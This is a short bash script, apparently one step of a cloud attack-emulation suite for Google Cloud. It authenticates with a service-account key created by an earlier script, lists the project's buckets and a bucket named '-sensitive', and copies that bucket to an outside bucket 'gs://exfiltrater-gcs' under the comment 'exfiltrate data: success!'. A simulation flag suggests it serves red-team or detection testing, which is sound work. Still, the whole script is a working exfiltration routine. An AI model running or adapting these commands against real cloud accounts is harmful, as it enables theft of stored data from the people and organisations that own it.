#!/usr/bin/env bash
source "$(dirname "$0")/common.sh"

PROJECT_ID="${PROJECT_DEFAULT:-mitre-default}"
PROJECT_NUMBER=$(get_project_number "${PROJECT_ID}")
run_gcloud config set project "$PROJECT_ID"

# authenticate
# Fail fast: the key is created by 1a_default.sh. Without it the activate
# call below fails with a cryptic gcloud error (real mode only — the
# simulation mock needs no key file).
if [ "${SIMULATE_GCP}" != "true" ] && [ ! -f key.json ]; then
    echo "[-] key.json not found in $(pwd): run 1a_default.sh first to create the service account key." >&2
    exit 1
fi
run_gcloud auth activate-service-account --key-file key.json

# find buckets in project
run_gsutil ls -p "${PROJECT_ID}"

# check contents in bucket
run_gsutil ls gs://"${PROJECT_ID}"-sensitive-ab16/

# exfiltrate data: success!
run_gsutil -m cp -R gs://"${PROJECT_ID}"-sensitive-ab16/ gs://exfiltrater-gcs
